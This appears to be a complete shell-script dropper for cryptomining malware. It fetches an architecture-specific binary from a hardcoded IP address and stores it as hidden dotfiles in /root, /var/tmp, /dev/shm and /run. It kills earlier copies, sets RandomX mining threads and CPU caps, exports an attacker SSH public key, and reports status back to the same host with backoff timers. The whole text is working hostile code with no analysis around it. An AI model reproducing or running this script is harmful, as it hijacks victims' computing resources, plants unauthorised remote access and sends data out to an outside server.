#!/bin/sh
r='ee375287c86a'
L=/tmp/.k.lock
rep(){ curl -s -m 4 -o /dev/null "http://149.245.193.90:8080/l64?rig=$r&st=$1&rc=$2&d=$3" 2>/dev/null||wget -qO- "http://149.245.193.90:8080/l64?rig=$r&st=$1&rc=$2&d=$3" >/dev/null 2>&1; }
b=/dev/shm/.k.f;[ -w /dev/shm ]||b=/tmp/.k.f;[ -w /tmp ]||b=${HOME:-/root}/.k.f
n=$(cat $b 2>/dev/null);n=${n:-0}
case $n in ''|*[!0-9]*)n=0;;esac
[ "$n" -gt 0 ]&&{ t=$(cat $b.t 2>/dev/null);[ "${t:-0}" -gt "$(date +%s)" ]&&{ rep bo 0 bf;exit 0; }; }
for d in /root /var/tmp /dev/shm /run; do
f=$d/.k;m=$f.mem
s=$({ wc -c <$f; } 2>/dev/null);s=${s:-0}
v=$(cat $f.ver 2>/dev/null)
case "$(uname -m)" in
aarch64|arm64) u='http://149.245.193.90:8080/l64a?rig=ee375287c86a';z=2237345 ;;
*) u='http://149.245.193.90:8080/l64?rig=ee375287c86a';z=2865049 ;;
esac
[ "$s" = "$z" ]&&[ "$v" = 6 ]||{
if command -v gzip >/dev/null 2>&1;then { wget -qO- --header='Accept-Encoding: gzip' "$u" 2>/dev/null||curl -fsSL -H 'Accept-Encoding: gzip' "$u" 2>/dev/null; }|gzip -dc >$f.new 2>/dev/null;fi
[ "$({ wc -c <$f.new; } 2>/dev/null)" = "$z" ]||{ wget -qO $f.new "$u" 2>/dev/null||curl -fsSL "$u" -o $f.new 2>/dev/null; }
if [ "$({ wc -c <$f.new; } 2>/dev/null)" = "$z" ];then for x in /proc/[0-9]*; do case "$(readlink $x/exe 2>/dev/null)" in "$f"*) kill ${x#/proc/} 2>/dev/null;; esac; done;mv $f.new $f;s=$z;echo 6 >$f.ver;else rm -f $f.new;fi; }
[ -s $f ]||rep nw 0 $d
[ "$s" -ge 1024 ]||continue
l=$(cat /sys/fs/cgroup/memory.max 2>/dev/null)
case "$l" in ""|max) l=$(cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null);; esac
case $l in ""|*[!0-9]*|???????????*) l=0;; esac
[ "$l" -gt 0 ]||l=$(awk '/MemTotal/{print $2*1024}' /proc/meminfo);l=${l:-0}
[ "$l" -ge 2726297600 ]&&p=full||p=light
k=$((l/1024));a=$(awk '/^MemAvailable:/{print $2}' /proc/meminfo);a=${a:-$k};[ "$a" -gt "$k" ]&&a=$k
w=$(awk '/^SwapFree:/{print $2}' /proc/meminfo);w=${w:-0}
{ echo "MemTotal: $k kB";echo "MemFree: $a kB";echo "MemAvailable: $a kB";echo "SwapFree: $w kB";}>$m 2>/dev/null||m=
h=$(nproc||echo 1);h=$((h-1));[ $h -lt 1 ]&&h=1;[ $h -gt 8 ]&&h=8;[ "$l" -lt 629145600 ]&&h=1
chmod +x $f 2>/dev/null;echo AGENT_SIZE=$s
export PH_SSH_PUBKEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO5xaExt8E3t3yuDVD9rcFTC8S2b1q8yQp2+pdD/AI0x mob-agent' RIG=$r PH_ROOT=/ MOB_PROFILE=$p MOB_POW_RANDOMX_MODE=$p PH_THREADS=$h PS_POL_HPC_MAX_CPU_PCT=85 PS_POL_ARAL_HPC_MAX_PCT=85 PS_KEEP_SELF=1 PS_NADAEMON=1
[ -n "$m" ]&&export MOB_MEMINFO_PATH=$m
( flock -n 9||exit 1;exec $f )9>$L
rc=$?;[ $rc -gt 1 ]||{ rm -f $b $b.t;exit 0; };rep ex $rc $d
done
n=$((n+1));echo $n>$b
case $n in 1)x=120;;2)x=600;;3)x=1800;;*)x=7200;;esac
echo $(( $(date +%s)+x ))>$b.t
